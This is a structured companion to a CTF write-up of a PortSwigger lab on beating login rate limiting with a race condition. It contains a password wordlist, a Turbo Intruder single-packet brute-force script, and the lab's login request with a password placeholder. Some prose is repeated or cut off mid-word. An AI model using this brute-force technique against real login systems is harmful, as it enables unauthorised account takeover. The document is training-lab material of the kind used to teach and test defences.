# Bypassing rate limits via race conditions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23D6C4F3B77080FD`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Race-Conditions/Race-Conditions-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Race-Conditions/Race-Conditions-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `csrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing rate limits via race conditions! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Bypassing rate limits via race conditions! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Bypassing rate limits via race conditions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Background
- Exploitation
- Exploitation (command 2)

## Tools

burpsuite, python

## Phases

### analysis: Background

This lab's login mechanism uses rate limiting to defend against brute-force attacks. However, this can be bypassed due to a race condition. To solve the lab: 1. Work out how to exploit the race condition to bypass the rate limit. 2. Successfully brute-force the password for the user carlos. 3. Log in and access the admin panel. 4. Delete the user carlos. You can log in to your account with the following credentials: wiener:peter. You should use the following list of potential passwords: Note Sol

Documented artifact:
123123
abc123
football
monkey
letmein
shadow
master
666666
qwertyuiop
123321
mustang
123456
password
12345678
qwerty
123456789
12345
1234
111111
1234567
dragon
1234567890
michael
x654321
superman
1qaz2wsx
baseball
7777777
121212
000000

### exploitation: Exploitation

Now, we can use "Turbo Intruder" to brute force carlos's password with bypassing rate limiting via race condition: In the Python editor, choose the examples/race-single-packet-attack.py Python template: In order to make it brute force user carlos's password, we'll need to modify the template to: And add %s string formatting placeholder in the password POST parameter in the HTTP request: Then launch the attack: In here, we found that there's a HTTP status code "302 Found", which means this reques

```python
def queueRequests(target, wordlists):

    # if the target supports HTTP/2, use engine=Engine.BURP2 to trigger the single-packet attack
    # if they only support HTTP/1, use Engine.THREADED or Engine.BURP instead
    # for more information, check out https://portswigger.net/research/smashing-the-state-machine
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           engine=Engine.BURP2
                           )

    wordlist = ['123123', 'abc123', 'football', 'monkey', 'letmein', 'shadow', 'master', '666666', 'qwertyuiop', '123321', 'mustang', '123456', 'password', '12345678', 'qwerty', '123456789', '12345', '1234', '111111', '1234567', 'dragon', '1234567890', 'michael', 'x654321', 'superman', '1qaz2wsx', 'baseball', '7777777', '121212', '000000']
    # the 'gate' argument withholds the final byte of each request until openGate is invoked
    for password in wordlist:
        engine.queue(target.req, password, gate='race1')

    # once every 'race1' tagged request has been queued
    # invoke engine.openGate() to send them in sync
    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### exploitation: Exploitation (command 2)

Now, we can use "Turbo Intruder" to brute force carlos's password with bypassing rate limiting via race condition: In the Python editor, choose the examples/race-single-packet-attack.py Python template: In order to make it brute force user carlos's password, we'll need to modify the template to: And add %s string formatting placeholder in the password POST parameter in the HTTP request: Then launch the attack: In here, we found that there's a HTTP status code "302 Found", which means this reques

Documented artifact:
POST /login HTTP/2
Host: 0a8700c60427bda288e290c7001500b5.web-security-academy.net
Cookie: session=4EAp3UZ022KeX6D50w7FESJoixZtTh5s

csrf=dL20kaRyH4RJaFOtxT5KbhLdJtVIZYwe&username=carlos&password=%s

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Race-Conditions/Race-Conditions-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Race-Conditions/Race-Conditions-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
